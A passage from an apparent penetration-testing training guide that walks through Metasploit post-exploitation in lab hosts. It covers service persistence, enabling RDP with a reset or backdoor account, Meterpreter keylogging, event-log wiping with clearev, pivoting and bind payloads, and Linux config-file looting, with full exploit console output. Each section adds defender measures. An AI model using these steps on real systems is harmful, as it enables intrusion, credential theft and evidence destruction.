  catch a new one. An open session proves nothing about a reboot.
- Forgetting that the service runs as SYSTEM. Fix: that is the benefit, and
  it is also why the payload must be able to run as a service.

**Worked example.** You have session 1 as Administrator on
WIN-OMCNBKR66MN. You set the 32-bit staged payload, `SESSION 1`, and run the
module. It writes `jkXfvof.exe` to the temp directory, creates service
`REoKeyV`, and session 2 opens as SYSTEM. You exit session 2, start a
handler, and session 3 arrives. The service is still there, and the cleanup
RC file tells you how to remove it.

**Lab question angle:** "Which option is required?" Answer: `SESSION`.
"Which payload does the module accept?" Answer: a 32-bit staged Windows
Meterpreter or shell reverse payload. "How do you prove persistence?"
Answer: exit the session and catch a new one from the service.

**Why it works and how defenders stop it:** services are a legitimate
autostart mechanism with SYSTEM rights. Defenders baseline the service list,
alert on new service creation, restrict who can create services, and check
the binary path of every new service against an allowlist.

**Memory aid:** write the exe, create the service, exit, catch it again.

### 3.23 Enabling RDP and Logging In

**In one line:** RDP is off by default, so you turn it on from a session,
set a password you know, and connect to the desktop.

**Theory in simple words.** The Remote Desktop Protocol (RDP) is a
proprietary GUI remote access protocol developed by Microsoft. It is used to
connect to and interact with a Windows system's desktop over the network. It
uses TCP port 3389 by default.

RDP is disabled by default on Windows. An MSF post module can enable it by
setting the registry keys that control it and opening the firewall rule. RDP
authentication needs a legitimate user account and that user's password in
clear text, so enabling the service is only half the job. You also need a
password you know.

Analogy: the building has a front door that is bricked shut. You can unbrick
it from inside, but you still need a key that fits the lock.

**How it works:**

1. A scan shows no port 3389, which means RDP is disabled.
2. You exploit another service and land a session.
3. `use post/windows/manage/enable_rdp` loads the module.
4. The module sets the RDP registry values and the firewall rule.
5. You set a password for an account you can use.
6. You connect with an RDP client such as `xfreerdp`.

**Hands-on: enable it, set a password, connect.**

The console banner and setup:

```text
+ -- --=[ 1972 exploits - 1088 auxiliary - 338 post ]
+ -- --=[ 562 payloads - 45 encoders - 10 nops ]
+ -- --=[ 7 evasion ]

msf5 > workspace -a RDP
[*] Added workspace: RDP
[*] Workspace: RDP

msf5 > setg RHOSTS 10.2.19.254
RHOSTS => 10.2.19.254

msf5 > db_nmap -sV 10.2.19.254
```

The scan:

```text
[*] Nmap: PORT      STATE SERVICE     VERSION
[*] Nmap: 80/tcp    open  http        BadBlue httpd 2.7
[*] Nmap: 135/tcp   open  msrpc       Microsoft Windows RPC
[*] Nmap: 139/tcp   open  netbios-ssn Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp open microsoft-ds Microsoft Windows Server 2008 R2 - 2012
[*] Nmap: 49152/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49153/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49154/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49155/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49163/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49165/tcp open  msrpc       Microsoft Windows RPC
```

There is no 3389 in the list. That absence is the finding: RDP is disabled.
BadBlue 2.7 on port 80 is the way in, using the module from block 3.18.

```text
msf5 exploit(windows/http/badblue_passthru) >
set target BadBlue\ EE\ 2.7\ Universal
msf5 exploit(windows/http/badblue_passthru) > exploit

[*] Started reverse TCP handler on 10.10.5.3:4444
[*] Trying target BadBlue EE 2.7 Universal...
[*] Sending stage (180291 bytes) to 10.2.19.254
[*] Meterpreter session 1 opened (10.10.5.3:4444 -> 10.2.19.254:49185)

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

The session is already SYSTEM, which is what the module needs. Then find the
RDP module:

```text
msf5 exploit(windows/http/badblue_passthru) > search enable_rdp

   #  Name                            Rank    Check
   -  ----                            ----    -----
   0  post/windows/manage/enable_rdp  normal  No

msf5 exploit(windows/http/badblue_passthru) >
use post/windows/manage/enable_rdp
```

The module has `ENABLE`, `USERNAME`, and `PASSWORD` options. With `ENABLE`
true it turns RDP on. With `USERNAME` and `PASSWORD` set it also creates or
updates that account, which saves you the manual step.

The manual route, which the capture uses:

```text
meterpreter > shell
C:\Windows\system32>net users

User accounts for \\

----------------------------------------------------------------------------
Administrator            Guest
The command completed with one or more errors.

C:\Windows\system32>net user administrator hacker_123321
The command completed successfully.
```

Part by part:

- `net users` lists the local accounts. Two: Administrator and Guest. The
  "completed with one or more errors" line is a quirk of this build when the
  machine name is empty in the output. The list is still valid.
- `net user administrator hacker_123321` sets the Administrator password to
  `hacker_123321`. That is the clear-text password RDP needs.
- Setting a password on a live account is a change to the target. In a lab
  it is fine. On an engagement it can lock out the real owner, so confirm
  before you do it.

Then connect from your machine:

```text
root@attackdefense:~# xfreerdp /u:administrator /p:hacker_123321 \
    /v:10.2.19.254
```

`/u` is the user, `/p` is the password, and `/v` is the target. FreeRDP opens
a window with the target's desktop. You are now interacting with the GUI as
an administrator, which is useful for anything that has no command-line
equivalent.

**Useful variations:**

- `set USERNAME backdoor` and `set PASSWORD Password123` on the module to
  create a dedicated account instead of changing Administrator's password.
- `set ENABLE false` to turn RDP back off during cleanup.
- `xfreerdp /v:10.2.19.254 /u:administrator /p:hacker_123321 /cert:ignore`
  when the target uses a self-signed certificate.
- `rdesktop -u administrator -p hacker_123321 10.2.19.254` is an older
  alternative client.

**Common mistakes and fixes:**

- Enabling RDP and connecting with no password. Fix: RDP will not accept a
  blank password for a remote logon by default. Set one.
- Forgetting the firewall. Fix: `enable_rdp` adds the rule. If you enable
  RDP by hand, add the rule too.
- Changing the Administrator password on a production host. Fix: create a
  separate account, or do not enable RDP at all.
- Reading the missing 3389 as a scan failure. Fix: it is the finding. RDP is
  off until you turn it on.

**Worked example.** A scan of 10.2.19.254 shows no 3389. You exploit BadBlue
and land as SYSTEM. You run `enable_rdp`, then set the Administrator password
to `hacker_123321` from a shell. You connect with `xfreerdp` and get the
desktop. The port that was absent is now open, and you have a GUI session.

**Lab question angle:** "Which port does RDP use?" Answer: 3389. "Why do you
need a password?" Answer: RDP authentication requires a legitimate account
and its clear-text password. "Which module enables RDP?" Answer:
`post/windows/manage/enable_rdp`.

**Why it works and how defenders stop it:** RDP is a legitimate remote
administration feature, so enabling it is a configuration change, not an
exploit. Defenders keep RDP behind a VPN or a jump host, require network
level authentication, restrict which accounts may log on remotely, and alert
on the registry and firewall changes that enable it.

**Memory aid:** no 3389, no RDP, until you turn it on and set a password.

### 3.24 Keylogging with Meterpreter

**In one line:** `keyscan_start` records what the user types, and
`keyscan_dump` reads it back.

**Theory in simple words.** Keylogging is the process of recording or
capturing the keystrokes entered on a target system. It is not limited to
post exploitation: there are plenty of programs and USB devices that capture
and transmit keystrokes. Meterpreter on Windows can capture the keystrokes
entered on the target and download them back to your system.

The capture works at the process level. Meterpreter hooks the input of the
process it is running inside, so it sees the keystrokes that process
receives. That is why you migrate into `explorer.exe` first: Explorer owns
the desktop, so it receives the input for every window the user types into.

Analogy: a microphone taped to one desk. It hears that desk's conversations,
not the whole building. Choose the desk where the typing happens.

**How it works:**

1. You have a Meterpreter session on Windows.
2. `pgrep explorer` finds the Explorer process ID.
3. `migrate` moves the session into it.
4. `keyscan_start` begins capturing.
5. `keyscan_dump` prints what has been captured so far.
6. `keyscan_stop` ends the capture.

**Hands-on: migrate, capture, read.**

The setup:

```text
meterpreter > sysinfo
Computer        : WIN-OMCNBKR66MN
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
Meterpreter     : x86/windows

meterpreter > getuid
Server username: WIN-OMCNBKR66MN\Administrator

meterpreter > pgrep explorer
2312

meterpreter > migrate 2312
[*] Migrating from 2780 to 2312...
[*] Migration completed successfully.
```

`Meterpreter : x86/windows` on an x64 host is fine for keylogging. The
migration is about which process receives the input, not about architecture.

The capture:

```text
meterpreter > keyscan_start

Starting the keystroke sniffer ...
meterpreter > keyscan_dump

Dumping captured keystrokes...
<Shift>Username<Shift>:<Shift>Admin<CR>
<Shift>Password<Shift>:L<^H>hacked321
```

Part by part:

- `Starting the keystroke sniffer` confirms the capture is running.
- `<Shift>` marks a shift key press. The user held shift for the capital
  letters, and the sniffer records the modifier rather than the shifted
  character.
- `<CR>` is carriage return, which is the Enter key.
- `L<^H>hacked321` is the interesting part. The user typed `L`, pressed
  Backspace, and then typed `hacked321`. `<^H>` is the control character for
  backspace. The real password is `hacked321`, not `Lhacked321`. Reading
  that correctly is the skill.

A second dump shows the buffer since the last read:

```text
meterpreter > keyscan_dump
Dumping captured keystrokes...

<CR>
<CR>
<Shift>This is some sample data<CR>
```

`keyscan_dump` returns what has accumulated since the previous dump, not the
whole history. That is why the second dump is short. A third dump is empty
because nothing was typed in between:

```text
meterpreter > keyscan_dump
Dumping captured keystrokes...

meterpreter > keyscan_stop
Stopping the keystroke sniffer...
```

Then a fresh start captures a command:

```text
meterpreter > keyscan_start
Starting the keystroke sniffer ...
meterpreter > keyscan_dump
Dumping captured keystrokes...
ipconfig<CR>
```

`ipconfig` is the user running a command. That tells you the user is active
and what they are doing, which is often more valuable than the password.

**Useful variations:**

- `keyscan_start -h` shows the options, including a delay before capture
  starts.
- `migrate` into `winlogon.exe` to capture logon keystrokes, which is where
  passwords are typed.
- `screenshot` and `screenshare` capture the screen instead of the keyboard.
- `keyscan_dump` on a schedule, so the buffer does not grow without bound.

**Common mistakes and fixes:**

- Running `keyscan_start` without migrating. Fix: the session captures the
  input of its own process, which may never receive any. Migrate to
  `explorer.exe`.
- Reading `L<^H>hacked321` as the password. Fix: `<^H>` is a backspace. The
  typed value is `hacked321`.
- Expecting the dump to repeat old keystrokes. Fix: each dump clears the
  buffer.
- Capturing for hours and getting a huge buffer. Fix: dump regularly and
  stop when you have what you need.

**Worked example.** You land as Administrator and migrate into Explorer. You
start the sniffer, and the user logs into an application. The dump shows
`<Shift>Username<Shift>:<Shift>Admin<CR>` and
`<Shift>Password<Shift>:L<^H>hacked321`. You read the backspace correctly
and write down `Admin` and `hacked321`. Then you stop the sniffer.

**Lab question angle:** "Which process should you migrate to first?" Answer:
`explorer.exe`. "What does `<^H>` mean?" Answer: a backspace character.
"Does `keyscan_dump` clear the buffer?" Answer: yes, each dump returns what
accumulated since the last one.

**Why it works and how defenders stop it:** the sniffer hooks the input path
of a process the user already trusts. Defenders detect it by watching for
process injection into Explorer, by monitoring for unusual process access,
and by treating any unexpected migration as an incident.

**Memory aid:** move to Explorer, start, dump, read the backspaces.

### 3.25 Windows Event Logs and clearev

**In one line:** Windows records everything in three event logs, and
`clearev` wipes all three.

**Theory in simple words.** Windows stores and catalogues the actions and
events performed on the system in the Windows event log. The logs are
categorised by what they store:

- Application logs: application events such as startups and crashes.
- System logs: system events such as startups and reboots.
- Security logs: security events such as password changes and
  authentication failures.

You read them in Event Viewer on Windows. They are the first stop for any
forensic investigator after a compromise has been detected, which is why
clearing your tracks is part of the post exploitation phase.

Analogy: a visitor book at the front desk. You cannot remove the pages you
already wrote on without someone noticing the book is thinner, but you can
make the book much less useful.

**How it works:**

1. Every logon, service start, and policy change writes a record.
2. The Security log holds the authentication events, which are the ones that
   point at you.
3. `clearev` in Meterpreter wipes the Application, System, and Security logs.
4. It prints how many records it removed from each.
5. The wipe itself is recorded as an event, so the absence becomes evidence.

**Hands-on: change a password, then clear the logs.**

The session and the change:

```text
meterpreter > sysinfo
Computer        : WIN-OMCNBKR66MN
OS              : Windows 2012 R2 (6.3 Build 9600).
Meterpreter     : x86/windows

meterpreter > getuid
Server username: WIN-OMCNBKR66MN\Administrator

meterpreter > shell
C:\Program Files (x86)\BadBlue\EE>net user administrator Password_123321
The command completed successfully.

C:\Program Files (x86)\BadBlue\EE>^C
Terminate channel 1? [y/N] y
```

`net user administrator Password_123321` changes the password, which writes
a Security event. `^C` interrupts the shell channel, and `y` confirms the
termination. You are back in Meterpreter.

Then the wipe:

```text
meterpreter > clearev
Wiping 255 records from Application...
Wiping 501 records from System...
Wiping 15901 records from Security...
```

Part by part:

- `clearev` takes no arguments. It targets the three classic logs.
- `255 records from Application` is the smallest log. Application events are
  written only when something notable happens to an application.
- `501 records from System` is the middle log. Service starts, driver loads,
  and reboots land here.
- `15901 records from Security` is by far the largest. Every logon, every
  privilege use, and every policy change writes here, so it grows fastest.
- The counts are the number of records removed, not the number of files.

**Useful variations:**

- `clearev` cannot clear a log that is open or protected. If a count is
  missing, the log was locked.
- `shell` then `wevtutil cl Security` clears one log from the command line.
- PowerShell `Clear-EventLog -LogName Security` does the same.
- On Linux, the equivalent is editing or removing files under `/var/log`.

> **ADDED CONTEXT:** clearing the Security log is itself a logged event.
> Windows writes event ID 1102, "The audit log was cleared", with the account
> that did it. A defender who sees 1102 knows the host was compromised even
> though the earlier records are gone. Professional engagements record what
> was cleared and report it rather than hiding it.

**Common mistakes and fixes:**

- Thinking `clearev` makes you invisible. Fix: the clear event remains, and
  the record counts are a fingerprint.
- Clearing logs before you finish. Fix: you may need the records to write the
  report. Save what you need first.
- Expecting `clearev` to clear PowerShell operational logs. Fix: it targets
  the three classic logs. Other logs need other tools.
- Running it without SYSTEM. Fix: the Security log needs high privilege to
  clear.

**Worked example.** You change the Administrator password from a shell, which
writes a Security event. Before you leave, you run `clearev` and it removes
255 Application records, 501 System records, and 15901 Security records. In
the report you note that the logs were cleared, because the 1102 event will
still be there and the client needs to know.

**Lab question angle:** "Which three logs does `clearev` wipe?" Answer:
Application, System, and Security. "Which log grows fastest?" Answer:
Security. "Does clearing the log remove all evidence?" Answer: no, the clear
itself is logged as event ID 1102.

**Why it works and how defenders stop it:** the logs are files on the system,
and SYSTEM can clear them. Defenders ship logs to a central collector in real
time, so a local wipe does not remove the copy, and they alert on event ID
1102 immediately.

**Memory aid:** three logs, one command, and the wipe is logged too.

### 3.26 Pivoting: Concept and autoroute

**In one line:** pivoting uses a host you already own as a router into the
private network behind it.

**Theory in simple words.** Pivoting is a post exploitation technique that
uses a compromised host to attack other systems on that host's private
internal network. After gaining access to one host, you can use it to exploit
other hosts on the same internal network that you could not reach before.
Meterpreter provides the ability to add a network route to the internal
subnet, and once the route exists you can scan and exploit the systems on it.

The diagram on page 44 shows the shape:

```text
   Attacker            Victim 1            Victim 2
  192.168.1.2        192.168.1.3          10.10.10.3
                     10.10.10.2

  Network: 192.168.1.0/24    Network: 10.10.10.10/24
```

Victim 1 has two interfaces. One faces the attacker on 192.168.1.0/24, and
one faces the internal network on 10.10.10.0/24. Victim 2 is only on the
internal network. You cannot route to 10.10.10.3 directly. You can route to
192.168.1.3, and 192.168.1.3 can route to 10.10.10.3.

Analogy: you cannot reach the back office from the street, but you can walk
through the shop and out the staff door.

**How it works:**

1. You compromise a host with two network interfaces.
2. `ipconfig` shows both interfaces and their subnets.
3. `run autoroute -s <subnet>` adds a route through the session.
4. MSF modules now send traffic for that subnet through the session.
5. You scan the internal hosts with an MSF module, not with system nmap.
6. You exploit a host on the far side, and the new session arrives through
   the pivot.

**Hands-on: read the interfaces and add the route.**

The setup:

```text
msf6 > workspace -a pivoting
[*] Added workspace: pivoting
[*] Workspace: pivoting

msf6 > db_nmap -sV 10.2.27.1
```

The scan shows the first host: 80 HFS 2.3, 135, 139, 445, 3389, and the
dynamic RPC range. You exploit HFS and land a session. Then you look at the
network from the target's point of view:

```text
Interface 1

Name           : AWS PV Network Device #0
Hardware MAC   : 02:5c:9a:74:9a:fc
MTU            : 9001
IPv4 Address   : 10.2.27.1
IPv4 Netmask   : 255.255.240.0
IPv6 Address   : fe80::7cfb:edd2:1dca:2aaa
IPv6 Netmask   : ffff:ffff:ffff:ffff::

Interface 2

Name           : Microsoft ISATAP Adapter #2
Hardware MAC   : 00:00:00:00:00:00
MTU            : 1280
IPv6 Address   : fe80::5efe:a02:1b01
IPv6 Netmask   : ffff:ffff:ffff:ffff:ffff:ffff:ffff:ffff
```

Part by part:

- `Interface 1` is the real adapter. `IPv4 Address : 10.2.27.1` is the
  target's address on the network you already reached.
- `IPv4 Netmask : 255.255.240.0` is the important value. That mask is a /20,
  not a /24. The subnet runs from 10.2.16.0 to 10.2.31.255, so there are
  about 4094 usable addresses behind this host.
- `MTU : 9001` is jumbo frames, typical of AWS. It does not affect the pivot.
- `Interface 2` is an ISATAP adapter with an all-zero MAC. It is a tunnel
  pseudo-interface, not a second network. Do not pivot through it.

Then the route:

```text
meterpreter > run autoroute -s 10.2.27.0/20

[!] Meterpreter scripts are deprecated. Try post/multi/manage/autoroute.
[!] Example: run post/multi/manage/autoroute OPTION=value [...]

[*] Adding a route to 10.2.27.0/255.255.240.0...
[+] Added route to 10.2.27.0/255.255.240.0 via 10.2.27.1

[*] Use the -p option to list all active routes
```

How to read it:

- The two `[!]` lines say the `run` form is deprecated and point at the post
  module. The old form still works, and the capture uses it.
- `Adding a route to 10.2.27.0/255.255.240.0` is the route being installed in
  MSF's routing table. It is not a route in your operating system. Only MSF
  modules use it.
- `Added route ... via 10.2.27.1` names the session's host as the gateway.
- `Use the -p option` is how you list the routes afterwards.

The route is the pivot. Without it, an MSF module aimed at 10.2.27.187 would
try to reach that address from your machine and fail. With it, the module
sends the traffic into the session, and the session forwards it.

**Useful variations:**

- `run autoroute -p` lists the active routes.
- `use post/multi/manage/autoroute` and `set SUBNET 10.2.27.0` is the
  supported form.
- `run autoroute -d -s 10.2.27.0/20` deletes a route.
- `sessions -n victim-1 -i 1` names the session, which makes the route table
  readable when several pivots are open.

**Common mistakes and fixes:**

- Using the target's /24 instead of its real mask. Fix: read
  `IPv4 Netmask`. A /20 covers far more than a /24, and a /24 route will miss
  hosts.
- Expecting system tools to use the route. Fix: `autoroute` only affects MSF
  modules. For system tools you need `portfwd` or a SOCKS proxy.
- Pivoting through an ISATAP or loopback interface. Fix: use the interface
  with a real MAC and a real IPv4 address.
- Forgetting to name the session. Fix: `sessions -n` makes the route and the
  session table readable.

**Worked example.** You land on 10.2.27.1 and run `ipconfig`. Interface 1 has
address 10.2.27.1 with mask 255.255.240.0, so the internal subnet is a /20.
You run `run autoroute -s 10.2.27.0/20` and MSF adds the route via
10.2.27.1. You name the session `victim-1`, and now every MSF module can
reach the 10.2.16.0/20 network through it.

**Lab question angle:** "What does `autoroute` actually change?" Answer: the
MSF routing table, not the operating system's. "Which value tells you the
subnet size?" Answer: `IPv4 Netmask`. "Which interface is not a real
network?" Answer: the ISATAP adapter with the all-zero MAC.

**Why it works and how defenders stop it:** a dual-homed host is a bridge by
design, and the session gives you its forwarding ability. Defenders segment
networks so that a compromised host cannot reach the management network, and
they monitor for a single host making connections to many internal
addresses.

**Memory aid:** read the netmask, add the route, name the session.

### 3.27 Pivoting: Port Forwarding and a Bind Payload

**In one line:** `portfwd` gives your machine a local port that tunnels to a
remote one, and a bind payload makes the far host open a port you can reach
through the route.

**Theory in simple words.** A route lets MSF modules reach the internal
subnet. It does not let your operating system's tools reach it, and it does
not help when the exploit needs a connection in a direction the route cannot
carry. Two tools solve those problems:

- `portfwd add -l <local> -p <remote> -r <host>` opens a listening port on
  your machine and forwards every connection through the session to
  `host:remote`. Now `nmap localhost -p <local>` scans the far host.
- A bind payload makes the target open a port and wait. MSF connects to it
  through the route. This is the reverse of the usual reverse payload.

Analogy: `portfwd` is a mail slot in the wall. You post a letter through it
and it lands in the back office. A bind payload is a hatch the back office
opens for you.

**How it works:**

1. You have a route into the internal subnet from block 3.26.
2. `sessions -n victim-1 -i 1` names and enters the pivot session.
3. `portfwd add -l 1234 -p 80 -r 10.2.27.187` creates the relay.
4. `db_nmap -sS -sV -p 1234 localhost` scans the relayed port.
5. For the exploit, you can use the relay or a bind payload.
6. `set payload windows/meterpreter/bind_tcp` makes the target listen.
7. `set RHOSTS 10.2.27.187` and `set LPORT 4433` point MSF at it.
8. The session opens through the pivot.

**Hands-on: relay a port, then bind a session.**

Name the session and scan the far host:

```text
msf6 exploit(windows/http/rejetto_hfs_exec) > sessions -n victim-1 -i 1
[*] Session 1 named to victim-1

msf6 exploit(windows/http/rejetto_hfs_exec) > sessions

  Id  Name      Type         Information
  --  ----      ----         -----------
  1   victim-1  meterpreter  x86/windows WIN-OMCNBKR66MN\Administrator
```

The `Name` column now says `victim-1`, which is much easier to follow than
session 1 when several pivots are open.

The scan through the route:

```text
msf6 > use auxiliary/scanner/portscan/tcp
msf6 auxiliary(scanner/portscan/tcp) > set RHOSTS 10.2.27.187
msf6 auxiliary(scanner/portscan/tcp) > set PORTS 1-100
msf6 auxiliary(scanner/portscan/tcp) > exploit

[+] 10.2.27.187: - 10.2.27.187:80 - TCP OPEN
[*] 10.2.27.187: - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

This is an MSF module, so it uses the route. Port 80 is open on the far
host. Now the relay:

```text
meterpreter > portfwd add -l 1234 -p 80 -r 10.2.27.187
[*] Local TCP relay created: :1234 <-> 10.2.27.187:80
```

Part by part:

- `-l 1234` is the port on your machine. Pick one that is free.
- `-p 80` is the port on the far host.
- `-r 10.2.27.187` is the far host.
- `Local TCP relay created` is the confirmation. Your machine now listens on
  1234 and forwards to 80 on the far host through the session.

Then scan the relay with system nmap:

```text
msf6 auxiliary(scanner/portscan/tcp) > db_namp -sS -sV -p 1234 localhost
[-] Unknown command: db_namp
msf6 auxiliary(scanner/portscan/tcp) > db_nmap -sS -sV -p 1234 localhost

[*] Nmap: Nmap scan report for localhost (127.0.0.1)
[*] Nmap: PORT     STATE SERVICE VERSION
[*] Nmap: 1234/tcp open  http    BadBlue httpd 2.7
```

The typo `db_namp` is in the capture and the console rejected it. The
corrected command works. The scan reports `BadBlue httpd 2.7` on port 1234,
which is the far host's port 80 seen through the relay. That is the proof the
tunnel works.

Now the exploit. The capture uses a bind payload:

```text
msf6 exploit(windows/http/badblue_passthru) > set payload
    windows/meterpreter/bind_tcp
payload => windows/meterpreter/bind_tcp
```

The options that matter:

| Option | Setting | What it does |
|---|---|---|
| RHOSTS | 10.2.27.187 | The far host |
| RPORT | 80 | The web server |
| LPORT | 4444 | The port the target will listen on |
| RHOST | (blank) | The target address for the bind |

`RHOST` is blank because the module fills it from `RHOSTS`. Then:

```text
msf6 exploit(windows/http/badblue_passthru) > set RHOSTS 10.2.27.187
msf6 exploit(windows/http/badblue_passthru) > set LPORT 4433
msf6 exploit(windows/http/badblue_passthru) > exploit

[*] Trying target BadBlue EE 2.7 Universal...
[*] Started bind TCP handler against 10.2.27.187:4433
[*] Sending stage (175174 bytes) to 10.2.27.187
[*] Meterpreter session 2 opened (10.2.27.1:49326 -> 10.2.27.187:4433)
```

How to read it:

- `Started bind TCP handler` is different from the reverse handler lines you
  have seen. A bind handler connects out; it does not listen.
- `Sending stage ... to 10.2.27.187` is the payload going over the
  connection MSF opened.
- The session arrow reads `10.2.27.1:49326 -> 10.2.27.187:4433`. The source
  address is the pivot host, not your machine. That is the pivot working.
- `sysinfo` on the new session reports `ATTACKDEFENSE`, Windows 2016+, a
  different host from the pivot.

**Useful variations:**

- `portfwd list` shows the active relays.
- `portfwd delete -l 1234` removes one.
- `portfwd add -l 3389 -p 3389 -r 10.2.27.187` then `xfreerdp /v:localhost`
  to reach a desktop through the pivot.
- `use auxiliary/server/socks_proxy` gives a SOCKS proxy for tools outside
  MSF.

**Common mistakes and fixes:**

- Scanning the far host with system nmap and getting nothing. Fix: system
  tools do not use the MSF route. Use `portfwd` or a SOCKS proxy.
- Choosing a local port that is already in use. Fix: `portfwd add` fails.
  Pick another.
- Using a reverse payload when the far host cannot reach you. Fix: use
  `bind_tcp`. The target listens, and MSF connects through the pivot.
- Forgetting that the bind port must be free on the target. Fix: pick a
  `LPORT` the target is not already using.

**Worked example.** You have a route into 10.2.16.0/20 through `victim-1`.
You scan 10.2.27.187 and find port 80. You add `portfwd -l 1234 -p 80 -r
10.2.27.187`, and `nmap localhost -p 1234` reports BadBlue 2.7. You run the
BadBlue module with `bind_tcp` and `LPORT 4433`, and session 2 opens from
10.2.27.1 to 10.2.27.187. The pivot now has a second host behind it.

**Lab question angle:** "What does `portfwd` do?" Answer: it opens a local
port and forwards it through the session to a remote host and port. "Why use
a bind payload?" Answer: the far host may not be able to reach you, so it
listens and you connect through the pivot. "Which address appears as the
source of the new session?" Answer: the pivot host's address.

**Why it works and how defenders stop it:** the pivot host forwards traffic
because that is what a router does. Defenders segment the network, block
outbound connections from servers, and alert on a host that starts listening
on a new port or making connections to many internal addresses.

**Memory aid:** route for MSF, portfwd for your tools, bind when they cannot
call back.

### 3.28 Linux Post Exploitation Modules

**In one line:** the Linux gather modules answer the same questions as the
Windows ones, and `enum_configs` alone fills your loot directory with the
files that hold credentials.

**Theory in simple words.** MSF provides post exploitation modules for both
Windows and Linux. The Linux gather set enumerates:

- System configuration
- Environment variables
- Network configuration
- Whether the host is a virtual machine
- User history

The last one is the Linux-specific gem. Shell history files record the
commands a user ran, and those commands often contain passwords typed on the
command line.

Analogy: the same clipboard of questions, with one extra question that only
makes sense on Unix: what did the last person type?

**How it works:**

1. You land a Linux session, usually a command shell from Samba or SSH.
2. `sessions -u` upgrades it to Meterpreter.
3. `sysinfo` and `getuid` describe the host and your rights.
4. `search enum_configs` finds the configuration gather module.
5. The module reads a list of known config files and writes each one to
   loot.
6. `loot` lists what it collected, and `cat` reads a file.

**Hands-on: from Samba shell to configuration loot.**

The setup:

```text
msf5 > workspace -a Linux_PE
[*] Added workspace: Linux_PE
[*] Workspace: Linux_PE

msf5 > setg RHOSTS 192.112.165.3
RHOSTS => 192.112.165.3

msf5 > db_nmap -sV 192.112.165.3
```

The scan:

```text
[*] Nmap: PORT    STATE SERVICE     VERSION
[*] Nmap: 139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup:
    WORKGROUP)
[*] Nmap: 445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup:
    WORKGROUP)
[*] Nmap: Service Info: Host: VICTIM-1
```

Two ports, one service, and a hostname. This is the Samba target from block
3.2, so the same module applies. The exploit gives a command shell as
session 1, and the upgrade gives Meterpreter:

```text
msf5 exploit(linux/samba/is_known_pipename) > sessions -u 1
[*] Executing 'post/multi/manage/shell_to_meterpreter' on session(s): [1]
[*] Upgrading session ID: 1
[*] Started reverse TCP handler on 192.112.165.2:4433
[*] Sending stage (985320 bytes) to 192.112.165.3
[*] Meterpreter session 2 opened (192.112.165.2:4433 -> 192.112.165.3:43166)
[*] Command stager progress: 100.00% (773/773 bytes)
```

`Command stager progress: 100.00% (773/773 bytes)` is the upload of the
stager through the shell. It is the last line of the upgrade and it confirms
every byte arrived.

Then describe the host:

```text
meterpreter > sysinfo
Computer     : 192.112.165.3
OS           : Debian 8.11 (Linux 5.4.0-88-generic)
Architecture : x64
BuildTuple   : i486-linux-musl
Meterpreter  : x86/linux

meterpreter > getuid
Server username: uid=0, gid=0, euid=0, egid=0

meterpreter > shell
/bin/bash -i
root@victim-1:/tmp# whoami
root
```

`Debian 8.11` with kernel `5.4.0-88-generic` is an odd combination: an old
distribution with a much newer kernel. That is typical of a container image.
`uid=0` and `whoami` both say root, so no privilege escalation is needed on
this host.

Find the configuration module:

```text
msf5 exploit(linux/samba/is_known_pipename) > searchenum_configs
^CInterrupt: use the 'exit' command to quit
msf5 exploit(linux/samba/is_known_pipename) > search enum_configs

   #  Name                          Rank    Check
   -  ----                          ----    -----
   1  post/linux/gather/enum_configs  normal  No

msf5 exploit(linux/samba/is_known_pipename) > use
    post/linux/gather/enum_configs
msf5 post(linux/gather/enum_configs) > show options

Module options (post/linux/gather/enum_configs):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SESSION                   yes       The session to run on
```

The first line is a typo: `searchenum_configs` is not a command, and the
console waited for input until `^C` interrupted it. The corrected `search
enum_configs` works. That is worth remembering: a command that produces no
output and no error is often waiting for something.

The module has one option, `SESSION`. Run it and read the loot:

```text
msf5 post(linux/gather/enum_configs) > loot

Loot
====

host           service  type             name
----           -------  ----             ----
192.112.165.3           linux.enum.conf  shells
192.112.165.3           linux.enum.conf  sepermit.conf
192.112.165.3           linux.enum.conf  ca-certificates.conf
192.112.165.3           linux.enum.conf  access.conf
192.112.165.3           linux.enum.conf  rpc
192.112.165.3           linux.enum.conf  ldap.conf
192.112.165.3           linux.enum.conf  sysctl.conf
```

The `content` and `path` columns are dropped here to fit the page. Each path
follows the pattern from block 3.12:

```text
/root/.msf4/loot/
20211126230647_Linux_PE_192.112.165.3_linux.enum.conf_788071.txt
```

Part by part:

- `shells` is `/etc/shells`, the list of valid login shells.
- `sepermit.conf` is `/etc/security/sepermit.conf`, which controls
  simultaneous logins per account.
- `access.conf` is `/etc/security/access.conf`, which controls who may log in
  from where.
- `ldap.conf` is the LDAP client configuration, which often contains a bind
  DN and a password.
- `sysctl.conf` is the kernel tuning file, which tells you what the
  administrator changed.
- `rpc` is `/etc/rpc`, the RPC service name map. It is the least interesting
  file in the list.

Read one:

```text
msf5 post(linux/gather/enum_configs) > cat
    /root/.msf4/loot/
    20211126230647_Linux_PE_192.112.165.3_linux.enum.conf_788071.txt
[*] exec: cat
    /root/.msf4/loot/
    20211126230647_Linux_PE_192.112.165.3_linux.enum.conf_788071.txt

# /etc/shells: valid login shells
/bin/sh
/bin/dash
/bin/bash
```

`cat` in msfconsole runs a local command and echoes it with an `[*] exec:`
prefix. The file content follows. This one is short and harmless. The
`ldap.conf` file is the one to read next, because it is the one that
regularly contains a credential.

**Useful variations:**

- `use post/linux/gather/enum_users_history` for the shell history files.
- `use post/linux/gather/enum_network` for interfaces, routes, and DNS.
- `use post/multi/gather/env` for environment variables.
- `use post/linux/gather/checkvm` to confirm a virtual machine.

**Common mistakes and fixes:**

- Typing `searchenum_configs` and waiting. Fix: it is two words. Press `^C`
  and retype.
- Running the module on a shell session. Fix: it needs Meterpreter. Upgrade
  first.
- Reading only the first loot file. Fix: `ldap.conf`, `access.conf`, and
  `sysctl.conf` are where the useful settings live.
- Assuming root means you are done. Fix: root in a container is not root on
